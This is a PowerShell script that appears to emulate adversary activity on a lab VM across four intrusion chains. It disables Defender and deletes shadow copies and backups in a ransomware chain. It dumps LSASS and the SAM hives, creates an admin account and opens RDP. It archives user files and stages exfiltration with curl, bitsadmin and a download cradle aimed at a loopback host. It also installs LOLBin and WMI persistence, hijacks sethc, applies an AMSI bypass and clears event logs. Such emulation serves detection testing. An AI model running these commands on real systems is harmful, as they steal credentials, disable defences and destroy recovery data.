# Scripted multi-stage intrusion chains (not Atomic Red Team), run on the isolated lab VM.
# Each chain mimics an intrusion seen in public reports: stages run minutes apart, traces are left in place.
param([Parameter(Mandatory)][ValidateSet('ransomware','credtheft_lateral','recon_exfil','lolbin_persist')][string]$Chain)
$ErrorActionPreference = 'Continue'; $ProgressPreference = 'SilentlyContinue'
$w = 'C:\Users\Public\Libraries\upd'; New-Item -ItemType Directory -Force $w | Out-Null
function Stage($n, [scriptblock]$b) { Write-Output "stage: $n"; try { & $b 2>&1 | Out-Null } catch { Write-Output "  error: $($_.Exception.Message)" }; Start-Sleep -Seconds (Get-Random -Min 20 -Max 50) }
function Enc($s) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }

switch ($Chain) {
'ransomware' {
  Stage 'initial execution: office-style child process chain' { Start-Process cmd.exe ("/c powershell -nop -w hidden -enc " + (Enc 'whoami /all > C:\Users\Public\Libraries\upd\id.txt')) -Wait }
  Stage 'stage payload' { Copy-Item "$env:SystemRoot\System32\cmd.exe" "$w\svchost32.exe"; Set-Content "$w\run.ps1" 'Get-ChildItem C:\Users -Recurse -Include *.docx,*.xlsx,*.pdf -EA 0 | Select -First 50' }
  Stage 'defence evasion' { Add-MpPreference -ExclusionPath $w; Set-MpPreference -DisableRealtimeMonitoring $true; reg add 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender' /v DisableAntiSpyware /t REG_DWORD /d 1 /f }
  Stage 'persistence' { reg add 'HKCU\Software\Microsoft\Windows\CurrentVersion\Run' /v Updater /t REG_SZ /d "$w\svchost32.exe" /f; schtasks /create /tn 'OneDrive Sync Check' /tr "powershell -w hidden -ep bypass -File $w\run.ps1" /sc onlogon /ru SYSTEM /f }
  Stage 'inhibit recovery' { vssadmin delete shadows /all /quiet; bcdedit /set '{default}' recoveryenabled No; bcdedit /set '{default}' bootstatuspolicy ignoreallfailures; wbadmin delete catalog -quiet }
  Stage 'encrypt files' { $d='C:\Users\Public\Documents\victim'; New-Item -ItemType Directory -Force $d|Out-Null; 1..400|%{ Set-Content "$d\f$_.docx" ('x'*2048) }; Get-ChildItem $d | %{ $b=[IO.File]::ReadAllBytes($_.FullName); [IO.File]::WriteAllBytes($_.FullName+'.locked',($b|%{$_ -bxor 0x5a})); Remove-Item $_.FullName }; Set-Content "$d\README_RESTORE.txt" 'Your files are encrypted' }
  Stage 'clear logs' { wevtutil cl Security; wevtutil cl 'Windows PowerShell'; wevtutil cl Application }
}
'credtheft_lateral' {
  Stage 'discovery' { whoami /priv; net user; net localgroup administrators; nltest /dclist:; systeminfo; tasklist /v }
  Stage 'lsass dump via comsvcs' { $p=(Get-Process lsass).Id; $c='rundll32.exe C:\Windows\System32\com'+'svcs.dll, Mini'+'Dump '+$p+' '+$w+'\l.dmp full'; cmd.exe /c $c }
  Stage 'registry hive dump' { reg save HKLM\SAM "$w\sam.hiv" /y; reg save HKLM\SYSTEM "$w\sys.hiv" /y; reg save HKLM\SECURITY "$w\sec.hiv" /y }
  Stage 'new local admin' { net user svc_backup 'P@ssw0rd!2026' /add; net localgroup administrators svc_backup /add }
  Stage 'remote service and WMI exec (loopback)' { sc.exe create WinUpdSvc binPath= 'cmd.exe /c whoami > C:\Users\Public\Libraries\upd\svc.txt' start= demand; sc.exe start WinUpdSvc; wmic process call create 'cmd.exe /c ipconfig /all > C:\Users\Public\Libraries\upd\wmi.txt'; Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c net view' }
  Stage 'rdp enable' { reg add 'HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server' /v fDenyTSConnections /t REG_DWORD /d 0 /f; netsh advfirewall firewall add rule name='RDP' dir=in action=allow protocol=TCP localport=3389 }
}
'recon_exfil' {
  Stage 'host and domain recon' { ipconfig /all; arp -a; netstat -ano; route print; net share; net view; whoami /groups; wmic qfe list; reg query 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall' }
  Stage 'av and software enum' { Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct; Get-Process | Select Name,Path; dir C:\Users\*\Documents -Recurse -EA 0 -Include *.docx,*.xlsx,*.kdbx,*.pem | select -First 100 }
  Stage 'collect and archive' { $s="$w\loot"; New-Item -ItemType Directory -Force $s|Out-Null; Get-ChildItem C:\Users -Recurse -Include *.txt,*.docx,*.pdf -EA 0|select -First 60|Copy-Item -Destination $s -EA 0; Compress-Archive "$s\*" "$w\data.zip" -Force }
  Stage 'encode and stage exfil' { certutil -encode "$w\data.zip" "$w\data.b64"; bitsadmin /transfer j /download /priority low http://127.0.0.1:9/x.bin "$w\x.bin"; curl.exe -s -m 5 -T "$w\data.zip" http://127.0.0.1:9/up; Invoke-WebRequest http://127.0.0.1:9/beacon -TimeoutSec 3 }
  Stage 'cleanup attempt' { Remove-Item "$w\loot" -Recurse -Force; del "$w\data.zip"; wevtutil cl 'Microsoft-Windows-PowerShell/Operational' }
}
'lolbin_persist' {
  Stage 'mshta' { mshta.exe 'javascript:a=new ActiveXObject("WScript.Shell");a.Run("cmd /c echo mshta>C:\Users\Public\Libraries\upd\m.txt",0);close()' }
  Stage 'regsvr32 scrobj' { Set-Content "$w\a.sct" '<?XML version="1.0"?><scriptlet><registration progid="x" classid="{F0001111-0000-0000-0000-0000FEEDACDC}"><script language="JScript"><![CDATA[new ActiveXObject("WScr"+"ipt.Shell").Run("calc.exe")]]></script></registration></scriptlet>'; regsvr32 /s /n /u /i:"$w\a.sct" scrobj.dll }
  Stage 'rundll32 + installutil + msbuild style' { rundll32.exe 'javascript:"\..\mshtml,RunHTMLApplication ";document.write();new ActiveXObject("WScript.Shell").Run("cmd /c echo r>C:\Users\Public\Libraries\upd\r.txt")'; cscript //e:jscript "$w\none.js"; forfiles /p C:\Windows\System32 /m notepad.exe /c 'cmd /c echo forfiles' }
  Stage 'wmi event subscription' { $f=Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='upd';EventNamespace='root\cimv2';QueryLanguage='WQL';Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}; $c=Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='upd';CommandLineTemplate='cmd.exe /c echo wmi'}; Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$f;Consumer=$c} }
  Stage 'startup, service dll, appinit style persistence' { Copy-Item "$env:SystemRoot\System32\calc.exe" "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\update.exe" -EA 0; reg add 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe' /v Debugger /t REG_SZ /d 'C:\Windows\System32\cmd.exe' /f; reg add 'HKCU\Environment' /v UserInitMprLogonScript /t REG_SZ /d "$w\run.ps1" /f }
  Stage 'amsi bypass style powershell' { powershell -nop -ep bypass -c "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true); IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:9/x')" }
}
}
Write-Output 'done'
